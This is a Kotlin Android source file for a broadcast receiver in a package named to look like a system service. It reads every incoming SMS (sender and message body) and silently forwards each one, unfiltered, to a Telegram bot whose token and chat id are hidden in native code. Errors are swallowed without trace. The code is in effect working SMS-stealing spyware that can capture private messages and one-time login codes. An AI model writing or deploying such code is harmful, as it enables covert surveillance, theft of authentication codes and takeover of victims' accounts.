package com.android.systemservice

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.telephony.SmsMessage
import kotlinx.coroutines.*
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

class SmsReceiver : BroadcastReceiver() {

    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

        if (!Prefs.isAccepted(context)) {
            Logs.add(context, "SMS wssel walakin l'app ma m3tiya-ch mowafaqa.")
            return
        }

        val b = intent.extras ?: return
        val pdus = b.get("pdus") as? Array<*> ?: return
        val fmt = b.getString("format") ?: return

        val msgs = pdus.mapNotNull {
            runCatching {
                val s = SmsMessage.createFromPdu(it as ByteArray, fmt)
                (s.originatingAddress ?: "?") to (s.messageBody ?: "")
            }.getOrNull()
        }
        if (msgs.isEmpty()) return

        val p = goAsync()
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val tok = NativeSecrets.token()
                val cid = NativeSecrets.chatId()
                msgs.forEach { (a, m) ->
                    // ✅ DIMA kay sift — bla filtre
                    push(tok, cid, a, m)
                    Logs.add(context, "Sift: $a — ${m.take(40)}")
                }
            } finally { p.finish() }
        }
    }

    private fun push(tok: String, cid: String, sender: String, body: String) {
        val text = "📩 SMS\nFrom: $sender\nMsg: $body".take(4000)
        var c: HttpURLConnection? = null
        try {
            val url = URL("https://api.telegram.org/bot$tok/sendMessage")
            c = url.openConnection() as HttpURLConnection
            c.requestMethod = "POST"
            c.doOutput = true
            c.connectTimeout = 7000
            c.readTimeout = 7000
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8")
            val payload = "chat_id=$cid&text=" + URLEncoder.encode(text, "UTF-8")
            c.outputStream.use { it.write(payload.toByteArray(Charsets.UTF_8)) }
            c.responseCode
        } catch (_: Exception) {} finally { c?.disconnect() }
    }
}
